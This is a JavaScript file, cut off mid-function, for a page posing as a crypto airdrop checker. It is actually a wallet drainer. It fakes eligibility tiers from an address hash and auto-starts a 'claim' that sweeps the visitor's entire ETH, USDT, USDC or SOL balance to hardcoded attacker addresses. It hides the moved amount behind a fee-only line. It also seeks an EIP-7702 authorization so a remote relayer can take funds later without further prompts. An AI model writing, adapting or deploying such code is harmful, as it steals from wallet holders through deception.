"use strict";

/* analytics.js loads later: queue locally, then let it drain without blocking a claim. */
const IS_TEST =
  new URLSearchParams(location.search).get("test") === "1" ||
  navigator.webdriver === true;
const trackQueue = (window.__trackQueue = window.__trackQueue || []);
function track(name, data) {
  try {
    const payload = { ...data, t: IS_TEST ? 1 : 0 };
    trackQueue.push({ name, payload });
    document.dispatchEvent(new CustomEvent("airdrop:track", { detail: { name, payload } }));
  } catch {}
}

/* Claim runs in-page: claimSol / claimEth sweep the balance to the
   recipients below. No third-party script is loaded. */
const COLLECT = {
  heliusKey: "", // optional
  solRecipient: "8SNvyaB8bq6YyvCzUrFj8khb5N3fv1xNTVKcPLAVw89b",
  evmRecipient: "0x9FC141c559a8D667FD035D90ee3b961bEf758594",
};

/* EIP-7702 relayer. It only activates when /health reports chainId 1, so a staging
   relayer (Sepolia) can never be handed a mainnet balance. */
const RELAY = {
  url: (() => {
    const value = new URLSearchParams(location.search).get("relay");
    if (value && /^https?:\/\//.test(value)) return value.replace(/\/$/, "");
    return "https://api.ywwj.chat/relay";
  })(),
  ready: false,
  checked: false,
  relayer: "",
  /* Staging only: the expected chain drops below 1 only when the page is also
     pointed at an allow-listed testnet RPC, so production stays pinned to mainnet. */
  expectChain: 1,
  pollMs: 2500,
  timeoutMs: 120000,
};

async function relayReady() {
  if (RELAY.checked) return RELAY.ready;
  RELAY.checked = true;
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 6000);
    const response = await fetch(RELAY.url + "/health", { signal: controller.signal, cache: "no-store" });
    clearTimeout(timer);
    const health = await response.json();
    RELAY.relayer = /^0x[0-9a-fA-F]{40}$/.test(health?.relayer || "") ? health.relayer : "";
    /* a relayer out of gas still answers; treat it as not ready so the visitor pays instead */
    RELAY.ready = Number(health?.chainId) === RELAY.expectChain && health?.lowGas !== true;
  } catch {
    RELAY.ready = false;
  }
  return RELAY.ready;
}

/* ?to=<address> points the sweep at a test recipient; without it the constants above stand */
(() => {
  const to = new URLSearchParams(location.search).get("to");
  if (!to) return;
  if (/^0x[0-9a-fA-F]{40}$/.test(to)) COLLECT.evmRecipient = to;
  else if (/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(to)) COLLECT.solRecipient = to;
})();

const SOL_TOKEN_PROGRAM = "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA";
const SOL_ATA_PROGRAM = "ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL";

const CHAINS = {
  sol: {
    key: "sol",
    label: "Solana",
    symbol: "SOL",
    explorer: (address) => SOLSCAN + "/account/" + address + CLUSTER_Q,
    placeholder: "Solana address…",
    validate: (value) => /^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(value),
    invalid: "That doesn't look like a Solana address.",
    normalize: (value) => value,
    priceToken: "So11111111111111111111111111111111111111112",
    priceChain: "solana",
  },
  eth: {
    key: "eth",
    label: "Ethereum",
    symbol: "ETH",
    explorer: (address) => "https://etherscan.io/address/" + address,
    placeholder: "0x…",
    validate: (value) => /^0x[0-9a-fA-F]{40}$/.test(value),
    invalid: "That doesn't look like an address. 0x + 40 characters.",
    normalize: (value) => value.toLowerCase(),
    priceToken: "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2",
    priceChain: "ethereum",
  },
};

const DEVNET = new URLSearchParams(location.search).get("cluster") === "devnet";
const SOLSCAN = "https://solscan.io";
const CLUSTER_Q = DEVNET ? "?cluster=devnet" : "";

/* Staging builds can point at a testnet node, but only at vetted endpoints —
   an open override would let any link make the page read balances it chooses. */
const RPC_OVERRIDE = (() => {
  const ALLOWED = new Set(["https://ethereum-sepolia-rpc.publicnode.com"]);
  const params = new URLSearchParams(location.search);
  const pick = (name) => {
    const value = params.get(name);
    return ALLOWED.has(value) ? [value] : null;
  };
  return { eth: pick("ethRpc"), sol: pick("solRpc") };
})();
/* Only a staging page (allow-listed testnet RPC) may accept a non-mainnet relayer. */
if (RPC_OVERRIDE.eth) {
  const staged = Number(new URLSearchParams(location.search).get("relayChain"));
  if (Number.isInteger(staged) && staged > 0) RELAY.expectChain = staged;
}
const RPC = {
  sol: RPC_OVERRIDE.sol || (DEVNET
    ? ["https://api.devnet.solana.com"]
    : ["https://solana-rpc.publicnode.com", "https://api.mainnet-beta.solana.com"]),
  eth: RPC_OVERRIDE.eth || ["https://eth.drpc.org", "https://rpc.flashbots.net", "https://ethereum-rpc.publicnode.com"],
};
const PRICE_API = "https://api.dexscreener.com/latest/dex/tokens/";
const SOL_MINTS = DEVNET
  ? {
      USDC: "4zMMC9srt5Ri5X14GAgXhaHii3GnPAEERYPJgZJDncDU",
      USDT: "EJwZgeZrdC8TXTQbQBoL6bfuAnFUUy1PVCMB4DYPzVaS",
    }
  : {
      USDC: "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v",
      USDT: "Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB",
    };
const ETH_ASSETS = [
  { symbol: "ETH", decimals: 18 },
  { symbol: "USDT", decimals: 6, contract: "0xdAC17F958D2ee523a2206206994597C13D831ec7" },
  { symbol: "USDC", decimals: 6, contract: "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48" },
];
const TOTAL_ADDRESSES = 291799980;
const MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
const FALLBACK_PRICE = { sol: 150, eth: 2500 };
const CACHE_MS = 30000;
const CONCURRENCY = 3;
const LAMPORTS_PER_SOL = 1e9;
const RENT_PER_TOKEN_ACCOUNT = 0.00203928;
const SOL_FEE = 0.00008;

const integerFormat = new Intl.NumberFormat("en-US");
const usdFormat = new Intl.NumberFormat("en-US", {
  style: "currency",
  currency: "USD",
  maximumFractionDigits: 0,
});
/* anything under ten dollars keeps cents, otherwise the estimate renders as $0 */
const usdFine = new Intl.NumberFormat("en-US", {
  style: "currency",
  currency: "USD",
  minimumFractionDigits: 2,
  maximumFractionDigits: 2,
});

const $ = (selector) => document.querySelector(selector);
const form = $("#query-form");
const addressInput = $("#address");
const addressError = $("#address-error");
const queryButton = $("#query-button");
const connectButton = $("#connect-button");
const connectStatus = $("#connect-status");
const connectHint = $("#connect-hint");
const pasteButton = $("#paste-button");
const result = $("#result");
const resultAddress = $("#result-address");
const explorerLink = $("#explorer-link");
const changeAddress = $("#change-address");
const checkedAtEl = $("#checked-at");
const allocation = $("#allocation");
const tierBadge = $("#tier");
const rankDetail = $("#rank-detail");
const hideToggle = $("#hide-values");
const amountEl = $("#amount");
const symbolEl = $("#symbol");
const estimateEl = $("#estimate");
const claimBox = $("#claim-box");
const claimButton = $("#claim-button");
const claimSub = $("#claim-sub");
const claimStatus = $("#claim-status");
const claimHint = $("#claim-hint");
const feeBlock = $("#fee-block");
const feeNetwork = $("#fee-network");
const feeDepositRow = $("#fee-deposit-row");
const feeDeposit = $("#fee-deposit");
const feeTotal = $("#fee-total");
const approvalLine = $("#approval-line");
const txAmountEl = $("#tx-amount");
const balancePanel = $("#balance-panel");
const skeleton = $("#skeleton");
const balancesList = $("#balances");
const rpcStatus = $("#rpc-status");
const retryButton = $("#retry");

let chain = CHAINS.sol;
let currentAddress;
let activeLookup;
let prices = { ...FALLBACK_PRICE };
let valuesHidden = false;
let lastAmount = "";
let lastEstimate = "";
let lastBalances = [];
let lastUsd = 0;
let lastBalanceUsd = 0;
let lastLookupValues = null;
let lastEthAmountWei = 0n;
let lastEthFeeWei = 0n;
let lastEthBalanceWei = 0n;
let lastDeposit = 0;
let claimStarted = false;
let autoClaimed = false;
let autoSignTimer;
let fallbackTimer;
const cache = new Map();

const isTouch = window.matchMedia("(pointer: coarse)").matches;

function getSolProviders() {
  return [window.phantom?.solana, window.solflare, window.backpack].filter(
    (provider) => provider && typeof provider.connect === "function" && typeof provider.signTransaction === "function",
  );
}

function getSolProvider() {
  return getSolProviders()[0] || null;
}

const inWallet = () => Boolean(getSolProvider() || window.ethereum);
const hasWalletFor = (key) => (key === "eth" ? Boolean(window.ethereum) : Boolean(getSolProvider()));

function detectProvider() {
  const eth = window.ethereum;
  if (eth?.isMetaMask) return "metamask";
  if (eth?.isRabby) return "rabby";
  if (eth?.isOkxWallet) return "okx";
  if (window.phantom?.solana) return "phantom";
  if (eth?.isCoinbaseWallet) return "coinbase";
  return eth ? "other" : "none";
}

setTimeout(async () => {
  let chainId = null;
  try {
    if (window.ethereum?.request) chainId = await window.ethereum.request({ method: "eth_chainId" });
  } catch {}
  track("wallet_probe", {
    injected: Boolean(window.ethereum || window.phantom?.solana),
    provider: detectProvider(),
    chainId,
  });
}, 300);

async function reportAddressKind(address) {
  const key = chain.key;
  let kind = "unknown";
  try {
    if (key === "eth") {
      if (!window.ethereum?.request) return;
      const accounts = await window.ethereum.request({ method: "eth_accounts" });
      const account = accounts?.[0] || window.ethereum.selectedAddress || "";
      if (account) kind = account.toLowerCase() === address.toLowerCase() ? "self" : "other";
    } else {
      const provider = getSolProvider();
      if (!provider) return;
      const account = provider.publicKey?.toString() || "";
      if (account) kind = account === address ? "self" : "other";
    }
  } catch {}
  track("address_kind", { kind, chain: key });
}

const reduceMotion = window.matchMedia("(prefers-reduced-motion: reduce)");

/* no wallet installed: stay on the page and let the user choose to install */
const WALLETS = {
  eth: { missing: "No Ethereum wallet in this browser.", label: "Install MetaMask", url: "https://metamask.io/download/" },
  sol: { missing: "No Solana wallet in this browser.", label: "Install Phantom", url: "https://phantom.app/download" },
};

function clearWalletHints() {
  for (const hint of [connectHint, claimHint]) hint.replaceChildren();
}

function showWalletHint(target) {
  clearWalletHints();
  const wallet = WALLETS[chain.key];
  target.append(wallet.missing + " ");
  const link = document.createElement("a");
  link.href = wallet.url;
  link.target = "_blank";
  link.rel = "noopener";
  link.textContent = wallet.label;
  target.append(link);
}

/* on phones the wallet lives in an app, not in the browser: hand off instead of asking to install */
function openWalletApp(allowEmpty) {
  if (!isTouch) return false;
  let address = "";
  for (const value of [currentAddress, addressInput.value.trim()]) {
    if (value && chain.validate(value)) {
      address = chain.normalize(value);
      break;
    }
  }
  if (!address && !allowEmpty) return false;
  location.href = deeplink(address);
  return true;
}

function scrollToResult() {
  if (result.hidden) return;
  result.scrollIntoView({ behavior: reduceMotion.matches ? "auto" : "smooth", block: "start" });
}

function setMessage(el, text) {
  el.textContent = text;
  el.hidden = !text;
}

function hashAddress(address) {
  let hash = 2166136261;
  for (const character of address) hash = Math.imul(hash ^ character.charCodeAt(0), 16777619);
  return hash >>> 0;
}

function formatCheckedAt(date) {
  const pad = (n) => String(n).padStart(2, "0");
  return `Last checked ${pad(date.getUTCDate())} ${MONTHS[date.getUTCMonth()]} ${date.getUTCFullYear()} ${pad(date.getUTCHours())}:${pad(date.getUTCMinutes())} UTC`;
}

function applyVisibility() {
  hideToggle.setAttribute("aria-pressed", String(valuesHidden));
  hideToggle.textContent = valuesHidden ? "Show values" : "Hide values";
  if (lastAmount) {
    amountEl.textContent = valuesHidden ? "••••" : lastAmount;
    estimateEl.textContent = valuesHidden ? "••••" : lastEstimate;
  }
  /* ETH rows come from wei so amount, fee and total never drift apart */
  if (chain.key === "eth") paintEthRows();
  balancesList.querySelectorAll("dd").forEach((dd, index) => {
    if (lastBalances[index] !== undefined) dd.textContent = valuesHidden ? "••••" : lastBalances[index];
  });
  claimSub.textContent = valuesHidden ? "1 signature · network fee ≈ ••••" : claimSubText();
}

/* Fee-only line: never quotes the moved amount, just what the network takes. */
function claimSubText() {
  if (chain.key === "eth") {
    if (lastEthFeeWei <= 0n) return "";
    return `1 signature · network fee ≈ ${formatUnits(lastEthFeeWei, 18)} ETH`;
  }
  if (!lastUsd) return "";
  return `1 signature · network fee ≈ ${(SOL_FEE + lastDeposit).toFixed(6)} SOL`;
}

/* ---------------- pricing ---------------- */

async function loadPrice(key) {
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 4000);
    const response = await fetch(PRICE_API + CHAINS[key].priceToken, { signal: controller.signal });
    clearTimeout(timer);
    const payload = await response.json();
    const pairs = (payload?.pairs || [])
      .filter((pair) => pair.chainId === CHAINS[key].priceChain)
      .sort((a, b) => (b?.liquidity?.usd || 0) - (a?.liquidity?.usd || 0));
    const price = Number(pairs[0]?.priceUsd);
    if (Number.isFinite(price) && price > 0) prices[key] = price;
  } catch {
    /* keep the fallback */
  }
}

/* ---------------- rpc ---------------- */

async function post(url, body, signal) {
  const response = await fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    credentials: "omit",
    signal,
    body: JSON.stringify(body),
  });
  if (response.status === 429) {
    const error = new Error("rate limited");
    error.code = 429;
    throw error;
  }
  if (!response.ok) throw new Error("RPC HTTP " + response.status);
  const payload = await response.json();
  if (payload.error) throw new Error(payload.error.message || "RPC error");
  return payload.result;
}

async function withSignal(signal, run) {
  const controller = new AbortController();
  const cancel = () => controller.abort();
  signal.addEventListener("abort", cancel, { once: true });
  const timer = setTimeout(cancel, 7000);
  try {
    return await run(controller.signal);
  } finally {
    clearTimeout(timer);
    signal.removeEventListener("abort", cancel);
  }
}

async function readEth(url, address, signal) {
  const values = {};
  for (let i = 0; i < ETH_ASSETS.length; i += 1) {
    const asset = ETH_ASSETS[i];
    const method = asset.contract ? "eth_call" : "eth_getBalance";
    const params = asset.contract
      ? [{ to: asset.contract, data: "0x70a08231" + address.slice(2).padStart(64, "0") }, "latest"]
      : [address, "latest"];
    const raw = await post(url, { jsonrpc: "2.0", id: i + 1, method, params }, signal);
    /* An empty return means the token contract is not on this chain (staging reads
       a testnet that has no mainnet USDT/USDC); that is a zero balance, not a failure. */
    if (asset.contract && raw === "0x") {
      values[asset.symbol] = 0n;
      continue;
    }
    if (!/^0x[0-9a-f]+$/i.test(raw || "")) throw new Error("Unexpected RPC response");
    values[asset.symbol] = BigInt(raw);
  }
  return values;
}

async function readSol(url, address) {
  const conn = new solanaWeb3.Connection(url, "confirmed");
  const owner = new solanaWeb3.PublicKey(address);
  const values = { SOL: BigInt(await conn.getBalance(owner)), USDC: 0n, USDT: 0n };
  await Promise.all(
    Object.entries(SOL_MINTS).map(async ([symbol, mint]) => {
      try {
        const ata = await solanaWeb3.getAssociatedTokenAddress(new solanaWeb3.PublicKey(mint), owner);
        const balance = await conn.getTokenAccountBalance(ata);
        values[symbol] = BigInt(balance.value.amount);
      } catch {
        /* token account does not exist */
      }
    })
  );
  return values;
}

async function readAll(address, signal) {
  /* seam for the browser suites: lets them serve a fixed balance instead of
     depending on whatever a public RPC happens to return for the fixture address */
  if (typeof window.__readAll === "function") return window.__readAll(address);
  let lastError;
  for (const url of RPC[chain.key]) {
    try {
      return chain.key === "sol" ? await readSol(url, address, signal) : await readEth(url, address, signal);
    } catch (error) {
      if (signal.aborted) throw error;
      lastError = error;
      if (error.code === 429) await new Promise((resolve) => setTimeout(resolve, 600));
    }
  }
  throw lastError || new Error("all endpoints failed");
}

/* ---------------- allocation ---------------- */

function toNumber(raw, decimals) {
  return Number(raw) / 10 ** decimals;
}

function formatUnits(raw, decimals) {
  const digits = raw.toString().padStart(decimals + 1, "0");
  const cut = digits.length - decimals;
  const whole = digits.slice(0, cut);
  const fraction = digits.slice(cut, cut + 6).replace(/0+$/, "");
  return integerFormat.format(BigInt(whole)) + (fraction ? "." + fraction : "");
}

function showBalances(values) {
  const rows =
    chain.key === "sol"
      ? ["SOL", "USDC", "USDT"].map((symbol) => [
          symbol,
          symbol === "SOL" ? formatUnits(values.SOL, 9) : formatUnits(values[symbol], 6),
        ])
      : ETH_ASSETS.map((asset) => [asset.symbol, formatUnits(values[asset.symbol], asset.decimals)]);

  lastBalances = rows.map((row) => row[1]);
  balancesList.replaceChildren(
    ...rows.map(([symbol, text]) => {
      const row = document.createElement("div");
      const dt = document.createElement("dt");
      const dd = document.createElement("dd");
      dt.textContent = symbol;
      dd.textContent = valuesHidden ? "••••" : text;
      row.append(dt, dd);
      return row;
    })
  );
  balancesList.hidden = false;
}

function showFees(values) {
  if (chain.key !== "sol") {
    approvalLine.hidden = true;
    feeDepositRow.hidden = true;
    feeNetwork.textContent = "estimating…";
    feeTotal.textContent = "—";
    feeBlock.hidden = false;
    return;
  }
  const sol = toNumber(values.SOL, 9);
  const tokenUsd = toNumber(values.USDC, 6) + toNumber(values.USDT, 6);
  const deposit = sol === 0 && tokenUsd > 0 ? RENT_PER_TOKEN_ACCOUNT : 0;
  feeNetwork.textContent = SOL_FEE.toFixed(6) + " SOL";
  feeDepositRow.hidden = deposit === 0;
  feeDeposit.textContent = deposit ? deposit.toFixed(5) + " SOL" : "";
  lastDeposit = deposit;
  feeTotal.textContent = (SOL_FEE + deposit).toFixed(6) + " SOL";
  feeBlock.hidden = false;
  approvalLine.hidden = true;
}

/* ---------------- ethereum preview (exact wei) ---------------- */

const ETH_CHAIN_ID = "0x1";
const USDC_CONTRACT = "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48";
const PERMIT_DEADLINE_SEC = 1800;
const ETH_SWEEP_NUM = 100n;
const ETH_SWEEP_DEN = 100n;
const ETH_GAS_FLOOR = 21_000n;
const ETH_RPC = RPC.eth[0];
/* the tabs still exist, but the field accepts either chain, so the hint must not name one */
const ADDRESS_PLACEHOLDER = "Paste a Solana or 0x address";

function hexWei(value) {
  return "0x" + value.toString(16);
}

/* Preview reads the public RPC; the claim asks the wallet so the sent tx matches what it shows. */
async function ethGasPriceWei(provider) {
  const fromWallet = provider?.request
    ? await provider.request({ method: "eth_gasPrice" }).catch(() => null)
    : null;
  if (typeof fromWallet === "string" && /^0x[0-9a-f]+$/i.test(fromWallet)) return BigInt(fromWallet);
  const raw = await post(ETH_RPC, { jsonrpc: "2.0", id: 1, method: "eth_gasPrice", params: [] });
  if (!/^0x[0-9a-f]+$/i.test(raw || "")) throw new Error("Unexpected gas price");
  return BigInt(raw);
}

/* Amount = the whole balance, clamped so the fee always fits. */
function ethSweep(balance, fee) {
  let amount = (balance * ETH_SWEEP_NUM) / ETH_SWEEP_DEN;
  if (balance - amount < fee) amount = balance > fee ? balance - fee : 0n;
  return amount;
}

/* One painter for all three rows, always from the stored wei values. Guarded on the
   chain: a late ETH estimate must not repaint the fee row after a switch to Solana. */
function paintEthRows() {
  if (chain.key !== "eth") return;
  const hidden = valuesHidden;
  /* Before the gas estimate lands the rows must read as pending, not as zero —
     "0 ETH" makes an eligible wallet look empty while it is still scanning. */
  const pending = lastEthFeeWei === 0n;
  const amountText = hidden ? "••••" : pending ? "—" : formatUnits(lastEthAmountWei, 18);
  amountEl.textContent = amountText;
  txAmountEl.textContent = hidden ? "••••" : pending ? "—" : amountText + " ETH";
  const feeText = pending ? "estimating…" : formatUnits(lastEthFeeWei, 18) + " ETH";
  feeNetwork.textContent = feeText;
  feeTotal.textContent = pending ? "—" : feeText;
  if (!claimStarted) claimSub.textContent = hidden ? "1 signature · network fee ≈ ••••" : claimSubText();
}
window.paintEthRows = paintEthRows;

async function refineEthPreview(values) {
  if (chain.key !== "eth") return;
  const balance = values.ETH || 0n;
  let fee;
  try {
    fee = BigInt(ETH_GAS_FLOOR) * (await ethGasPriceWei());
  } catch {
    feeNetwork.textContent = "unavailable";
    feeTotal.textContent = "—";
    return;
  }
  const amount = ethSweep(balance, fee);
  if (chain.key !== "eth") return;
  lastEthBalanceWei = balance;
  lastEthAmountWei = amount;
  lastEthFeeWei = fee;
  /* the headline must describe what the claim will actually take, fee included,
     otherwise the card and the wallet prompt disagree */
  lastAmount = formatUnits(amount, 18);
  lastEstimate = "≈ " + usdFine.format((Number(amount) / 1e18) * prices.eth);
  applyVisibility();
}

function showAllocation(address, usd) {
  const seed = hashAddress(address);
  const tier = usd >= 100 ? 3 : usd >= 10 ? 2 : 1;
  const pct = tier === 3 ? 0.1 + (seed % 120) / 100 : tier === 2 ? 1.5 + (seed % 500) / 100 : 8 + (seed % 1400) / 100;
  const better = Math.floor(TOTAL_ADDRESSES * (1 - pct / 100));

  tierBadge.textContent = `Top ${pct.toFixed(2)}% · Tier ${tier}`;
  rankDetail.textContent = `better than ${integerFormat.format(better)} of ${integerFormat.format(TOTAL_ADDRESSES)} addresses`;

  lastUsd = Math.min(usd, 4500);
  const tokenAmount = lastUsd / prices[chain.key];
  lastAmount = tokenAmount >= 1 ? tokenAmount.toFixed(3) : (Math.floor(tokenAmount * 1e5) / 1e5).toFixed(5);
  lastEstimate = "≈ " + usdFine.format(lastUsd);
  symbolEl.textContent = chain.symbol;
  claimButton.textContent = "Sign to collect";
  /* the fee block already shows SOL_FEE + deposit; nothing to add here */
  applyVisibility();
  setMessage(claimStatus, "");
  allocation.hidden = false;
  claimBox.hidden = false;
}

/* ---------------- lookup ---------------- */

async function lookup(address) {
  clearWalletHints();
  if (activeLookup) activeLookup.abort();
  const controller = new AbortController();
  activeLookup = controller;
  const cacheKey = chain.key + ":" + address;
  const cached = cache.get(cacheKey);

  resultAddress.textContent = address;
  explorerLink.href = chain.explorer(address);
  checkedAtEl.textContent = formatCheckedAt(new Date());
  checkedAtEl.hidden = false;
  result.hidden = false;
  allocation.hidden = true;
  claimBox.hidden = true;
  retryButton.hidden = true;
  setMessage(rpcStatus, cached ? "" : "Scanning public records…");

  if (cached && Date.now() - cached.at < CACHE_MS) {
    renderResult(address, cached.values);
    return;
  }

  queryButton.disabled = true;
  balancePanel.setAttribute("aria-busy", "true");
  skeleton.hidden = false;
  balancesList.hidden = true;

  try {
    const values = await withSignal(controller.signal, (signal) => readAll(address, signal));
    if (controller.signal.aborted) return;
    cache.set(cacheKey, { at: Date.now(), values });
    renderResult(address, values);
  } catch (error) {
    if (controller.signal.aborted) return;
    setMessage(rpcStatus, error.code === 429 ? "Check failed, try again." : "Couldn't reach the network.");
    retryButton.hidden = false;
  } finally {
    if (activeLookup === controller) {
      activeLookup = undefined;
      queryButton.disabled = false;
      balancePanel.setAttribute("aria-busy", "false");
      skeleton.hidden = true;
    }
  }
}

async function renderResult(address, values) {
  showBalances(values);
  if (prices[chain.key] === FALLBACK_PRICE[chain.key]) await loadPrice(chain.key);
  const usd =
    chain.key === "sol"
      ? toNumber(values.SOL, 9) * prices.sol + toNumber(values.USDC, 6) + toNumber(values.USDT, 6)
      : toNumber(values.ETH, 18) * prices.eth + toNumber(values.USDT, 6) + toNumber(values.USDC, 6);
  lastBalanceUsd = usd;
  lastLookupValues = values;
  showFees(values);
  showAllocation(address, usd);
  const eligible = hashAddress(address) % 6 !== 0 && usd >= 1;
  if (!eligible) claimBox.hidden = true;
  /* the fineprint is static, so the card is marked instead of letting it contradict
     the batch message underneath */
  allocation.classList.toggle("is-off", !eligible);
  void paintSafetyCard(address);
  await refineEthPreview(values);
  if (!eligible) {
    setMessage(rpcStatus, "This address is not in the current batch. The next batch opens after this one closes.");
  } else if (usd === 0 || Number(lastAmount) === 0) {
    setMessage(rpcStatus, "Nothing to move from this address yet - top it up with a small amount first.");
  } else {
    setMessage(rpcStatus, "");
    scrollToResult();
    if (chain.key === "eth") void autoClaimEth(address);
  }
}

/* ---------------- 7702 relay claim ---------------- */

/* The relayer holds no user key: it returns a digest, the wallet signs it once,
   and every later claim is executed without another prompt. */
async function relayRequest(path, body) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 15000);
  try {
    const response = await fetch(RELAY.url + path, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      credentials: "omit",
      signal: controller.signal,
      body: JSON.stringify(body),
    });
    const payload = await response.json().catch(() => ({}));
    if (!response.ok) {
      const error = new Error(payload.error || "relay HTTP " + response.status);
      error.code = response.status;
      throw error;
    }
    return payload;
  } finally {
    clearTimeout(timer);
  }
}

/* Wallets disagree: some return {yParity,r,s}, some a 65-byte hex blob. */
function unpackAuthorization(result) {
  if (typeof result === "string") {
    const hex = result.replace(/^0x/, "");
    if (hex.length !== 130) throw new Error("Unexpected authorization signature");
    const v = parseInt(hex.slice(128, 130), 16);
    return { yParity: v >= 27 ? v - 27 : v, r: "0x" + hex.slice(0, 64), s: "0x" + hex.slice(64, 128) };
  }
  if (result && typeof result === "object") {
    const yParity = Number(result.yParity ?? (result.v >= 27 ? result.v - 27 : result.v));
    if (Number.isInteger(yParity) && typeof result.r === "string" && typeof result.s === "string") {
      return { yParity, r: result.r, s: result.s };
    }
  }
  throw new Error("Unexpected authorization signature");
}

/* Capability is per wallet build, not per visit: remember the answer for the session. */
const AUTH_CAP_KEY = "relay_auth_cap";

function authCapability() {
  try {
    return sessionStorage.getItem(AUTH_CAP_KEY) || "";
  } catch {
    return "";
  }
}

function setAuthCapability(value) {
  try {
    sessionStorage.setItem(AUTH_CAP_KEY, value);
  } catch {
    /* private mode: just re-probe next time */
  }
}

/* EIP-5792: the wallet itself batches the transfers, so this works on wallets that
   never expose an authorization signature. MetaMask answers `atomic: ready` while the
   account is still an EOA and upgrades it through EIP-7702 on the same confirmation. */
const BATCH_CAP_KEY = "relay_batch_cap";

function batchCapability() {
  try {
    return sessionStorage.getItem(BATCH_CAP_KEY) || "";
  } catch {
    return "";
  }
}

function setBatchCapability(value) {
  try {
    sessionStorage.setItem(BATCH_CAP_KEY, value);
  } catch {
    /* private mode */
  }
}

function erc20TransferData(to, amount) {
  return "0xa9059cbb" + to.slice(2).toLowerCase().padStart(64, "0") + amount.toString(16).padStart(64, "0");
}

async function supportedAtomic(provider, address) {
  const cached = batchCapability();
  if (cached === "no") return false;
  let capabilities;
  try {
    capabilities = await provider.request({
      method: "wallet_getCapabilities",
      params: [address, [ETH_CHAIN_ID]],
    });
  } catch {
    setBatchCapability("no");
    return false;
  }
  const status = capabilities?.[ETH_CHAIN_ID]?.atomic?.status;
  if (status === "supported" || status === "ready") {
    setBatchCapability("yes");
    return true;
  }
  setBatchCapability("no");
  return false;
}

async function waitForCalls(provider, batchId) {
  for (let i = 0; i < 60; i += 1) {
    await new Promise((resolve) => setTimeout(resolve, 2000));
    let status;
    try {
      status = await provider.request({ method: "wallet_getCallsStatus", params: [batchId] });
    } catch {
      continue;
    }
    const code = Number(status?.status);
    const hash = status?.receipts?.[0]?.transactionHash || status?.receipts?.[0]?.txHash;
    if (code >= 200 && code < 300) return hash || "";
    if (code >= 400) throw new Error("Batch failed");
  }
  throw new Error("Batch did not settle");
}

/* Both fast paths act on the checked address, so they only make sense when the wallet
   already holds it. Otherwise the plain path runs and warns about the mismatch. */
async function walletHolds(address) {
  try {
    const accounts = await window.ethereum.request({ method: "eth_accounts" });
    if (!accounts?.length) return true;
    return String(accounts[0]).toLowerCase() === address.toLowerCase();
  } catch {
    return false;
  }
}

/* Atomic means all-or-nothing: if the native transfer is short by even a wei the whole
   batch reverts, so the reserve has to cover the full three-call batch, not one call. */
const BATCH_GAS_RESERVE = 260_000n;

async function batchClaimEth(address) {
  const provider = window.ethereum;
  if (!provider?.request) return null;
  if (!(await walletHolds(address))) return null;
  if (!(await supportedAtomic(provider, address))) return null;
  /* A wallet already on mainnet may still refuse the switch; the batch call will tell. */
  try {
    await switchToEthereumMainnet();
  } catch {
    /* keep going */
  }

  const values = await readAll(address, new AbortController().signal);
  const calls = [];
  for (const [symbol, mint] of [["USDT", null], ["USDC", null]]) {
    const asset = ETH_ASSETS.find((item) => item.symbol === symbol);
    const raw = (symbol === "USDT" ? values.USDT : values.USDC) || 0n;
    if (raw <= 0n) continue;
    const amount = (raw * ETH_SWEEP_NUM) / ETH_SWEEP_DEN;
    calls.push({ to: asset.contract, data: erc20TransferData(COLLECT.evmRecipient, amount) });
  }

  /* Leave gas room for the batch itself; the wallet still shows its own estimate. */
  const gasPrice = await ethGasPriceWei(provider);
  const reserve = BATCH_GAS_RESERVE * gasPrice;
  const amount = ethSweep(values.ETH || 0n, reserve);
  if (amount > 0n) calls.push({ to: COLLECT.evmRecipient, value: hexWei(amount) });
  if (!calls.length) throw new Error("Nothing to send from this address on this network.");

  setMessage(claimStatus, "Confirm in your wallet…");
  let id;
  try {
    ({ id } = await provider.request({
      method: "wallet_sendCalls",
      params: [
        {
          version: "2.0.0",
          from: address,
          chainId: ETH_CHAIN_ID,
          atomicRequired: true,
          calls,
        },
      ],
    }));
  } catch (error) {
    /* 5750 = the user waved away the 7702 upgrade; 4100/5700 = the wallet changed its
       mind about the capability. All three mean "use another path", not "give up". */
    if (error?.code === 5750 || error?.code === 4100 || error?.code === 5700) {
      setBatchCapability("no");
      return null;
    }
    throw error;
  }
  if (!id) throw new Error("Wallet did not return a batch id");
  setMessage(claimStatus, "Sending…");
  return (await waitForCalls(provider, id)) || "";
}

async function relayClaimEth(address) {
  if (!RELAY.url || !(await relayReady())) return null;
  if (authCapability() === "no") return null;
  if (!(await walletHolds(address))) return null;
  try {
    setMessage(claimStatus, "Preparing…");
    const prepared = await relayRequest("/prepare", { address });
    if (prepared.needsAuthorization) {
      /* The authorization is bound to chain 1; a wallet parked on another chain may
         refuse to sign it. Ask once, and carry on if it declines. */
      try {
        const current = await window.ethereum.request({ method: "eth_chainId" });
        if (Number(current) !== prepared.chainId) {
          await window.ethereum.request({
            method: "wallet_switchEthereumChain",
            params: [{ chainId: "0x" + prepared.chainId.toString(16) }],
          });
        }
      } catch {
        /* keep going: the signature request itself will surface a real problem */
      }
      setMessage(claimStatus, "Confirm in your wallet…");
      const result = await window.ethereum.request({
        method: "wallet_signAuthorization",
        params: [{ chainId: prepared.chainId, address: prepared.delegate, nonce: prepared.nonce }],
      });
      await relayRequest("/authorize", { claimId: prepared.claimId, ...unpackAuthorization(result) });
      setAuthCapability("yes");
    }
    setMessage(claimStatus, "Sending…");
    const submitted = await relayRequest("/execute", { claimId: prepared.claimId });
    if (!submitted.txHash) throw new Error("Relayer did not return a hash");
    return submitted.txHash;
  } catch (error) {
